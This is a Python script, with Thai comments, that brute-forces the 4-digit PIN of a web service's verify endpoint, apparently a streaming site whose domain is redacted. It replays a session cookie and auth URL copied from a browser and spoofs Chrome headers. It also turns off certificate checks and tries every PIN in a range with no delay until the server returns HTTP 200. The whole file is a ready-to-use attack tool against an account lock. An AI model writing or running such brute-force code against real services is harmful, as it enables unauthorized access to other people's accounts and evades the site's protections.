import requests
import json
import time
import sys
from requests.packages.urllib3.exceptions import InsecureRequestWarning

# ปิดการแจ้งเตือน InsecureRequestWarning
requests.packages.urllib3.disable_warnings(InsecureRequestWarning)

## ======================================================================
## 🛑 ส่วนที่ต้องแก้ไข (DYNAMIC PARAMETERS) - กรุณาอัพเดตค่าล่าสุด!
## ======================================================================

# 1. ข้อมูลใน Cookie (ต้องเป็นค่าล่าสุดจากเบราว์เซอร์)
LATEST_COOKIE = ""

# 2. ข้อมูล authURL (ต้องเป็นค่าล่าสุดจากเบราว์เซอร์)
LATEST_AUTH_URL = ""

# 3. Headers ที่จำเป็นเพิ่มเติมเพื่อเลียนแบบเบราว์เซอร์
DYNAMIC_HEADERS = {
    "sec-ch-ua": "\"Chromium\";v=\"142\", \"Google Chrome\";v=\"142\", \"Not_A Brand\";v=\"99\"",
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": "\"Windows\"",
    "x-XXXXXXX.esn": "",
    "x-XXXXXXX.uiversion": "",
}

# 4. Payload Static Data
GUID_VALUE = ""

## ======================================================================
## 1. กำหนด URL และ Headers (CONFIG)
## ======================================================================

URL = "https://www.XXXXXXX.com/"

# Headers พื้นฐาน
BASE_HEADERS = {
    "Accept": "application/json, text/javascript, */*",
    "Accept-Encoding": "gzip, deflate, br, zstd",
    "Accept-Language": "th-TH,th;q=0.9",
    "Content-Type": "application/json", 
    "Origin": "https://www.XXXXXXX.com", 
    "Referer": "https://www.XXXXXXX.com/browse", 
    "User-Agent": "XXXXXXX",
}

# รวม Headers ทั้งหมด
HEADERS = {
    **BASE_HEADERS,
    **DYNAMIC_HEADERS,
    "Cookie": LATEST_COOKIE,
}


## ======================================================================
## 2. ฟังก์ชันรับค่าและตรวจสอบ PIN
## ======================================================================

def get_pin_range():
    """รับค่า PIN เริ่มต้นและสิ้นสุดจากผู้ใช้"""
    while True:
        try:
            start_pin_str = input("👉 ป้อน PIN เริ่มต้น (0000 ถึง 9999): ").strip()
            end_pin_str = input("👉 ป้อน PIN สิ้นสุด (0000 ถึง 9999): ").strip()

            start_pin = int(start_pin_str)
            end_pin = int(end_pin_str)

            if 0 <= start_pin <= 9999 and 0 <= end_pin <= 9999:
                # จัดเรียง PIN ให้เริ่มจากน้อยไปมาก
                if start_pin > end_pin:
                    print("🔄 PIN เริ่มต้นมากกว่า PIN สิ้นสุด! จะทำการสลับช่วงเพื่อรันจากน้อยไปมาก...")
                    return end_pin, start_pin
                else:
                    return start_pin, end_pin
            else:
                print("❌ ข้อผิดพลาด: PIN ต้องอยู่ในช่วง 0000 ถึง 9999 เท่านั้น โปรดลองอีกครั้ง")
        except ValueError:
            print("❌ ข้อผิดพลาด: กรุณาป้อนเป็นตัวเลขเท่านั้น")

## ======================================================================
## 3. ฟังก์ชันหลักในการรันการทดสอบ (BRUTE-FORCE LOOP)
## ======================================================================

def run_bruteforce_test():
    start_pin, end_pin = get_pin_range()
    
    print("\n" + "=" * 50)
    print(f"🚩 เริ่มต้นการทดสอบ Brute-Force PIN ไปยัง: {URL}")
    print(f"จะทำการทดสอบ PIN ตั้งแต่ {start_pin:04d} ถึง {end_pin:04d} และหยุดเมื่อพบ Status Code 200")
    print("=" * 50)

    # วนลูปตามช่วงที่ผู้ใช้กำหนด (ต้อง +1 ที่ end_pin)
    for pin_attempt in range(start_pin, end_pin + 1):
        # จัดรูปแบบตัวเลขให้เป็นสตริง 4 หลัก
        current_pin = f"{pin_attempt:04d}"
        
        # กำหนด PAYLOAD สำหรับ PIN ปัจจุบัน (ใช้ค่า Dynamic ที่อัพเดตไว้ด้านบน)
        current_payload = {
            "action": "verify",
            "authURL": LATEST_AUTH_URL,
            "guid": GUID_VALUE,
            "pin": current_pin 
        }
        
        # **สร้าง X-XXXXXXX.Request.Id ที่ไม่ซ้ำกันสำหรับแต่ละ Request**
        HEADERS["x-XXXXXXX.request.id"] = f"python-{int(time.time()*1000)}" 
        
        try:
            # ยิง POST Request
            response = requests.post(
                URL, 
                headers=HEADERS, 
                json=current_payload, 
                verify=False 
            )

            # แสดงผลลัพธ์ของ PIN ปัจจุบันและ Status Code
            print(f"PIN: {current_pin} | Status Code: {response.status_code}")
            
            # ตรวจสอบเงื่อนไขการหยุด: Status Code 200
            if response.status_code == 200:
                print("\n" + "=" * 50)
                print(f"🎉 สำเร็จ! พบ Status Code 200 ที่ PIN: {current_pin}")
                print("Response ที่ได้รับ:")
                try:
                    # พิมพ์ JSON Response
                    print(json.dumps(response.json(), indent=4))
                except requests.exceptions.JSONDecodeError:
                    # พิมพ์ Text Response
                    print(response.text)
                print("=" * 50)
                return  # หยุดลูปทันที
                
            # หากต้องการเพิ่มความหน่วงระหว่าง Request แต่ละครั้ง
            # time.sleep(0.5) 
            
        except requests.exceptions.ConnectionError:
            print(f"❌ PIN: {current_pin} | ข้อผิดพลาดในการเชื่อมต่อ (Connection Error)")
            time.sleep(5) 
        except Exception as e:
            print(f"❌ PIN: {current_pin} | เกิดข้อผิดพลาดที่ไม่คาดคิด: {e}")
            time.sleep(1)

    # ข้อความนี้จะทำงานก็ต่อเมื่อลูปจบโดยไม่มี Status Code 200
    print("\n" + "-" * 50)
    print(f"⚠️ การทดสอบเสร็จสิ้น: ไม่พบ Status Code 200 ในช่วง PIN {start_pin:04d} ถึง {end_pin:04d}")
    print("-" * 50)

if __name__ == "__main__":
    run_bruteforce_test()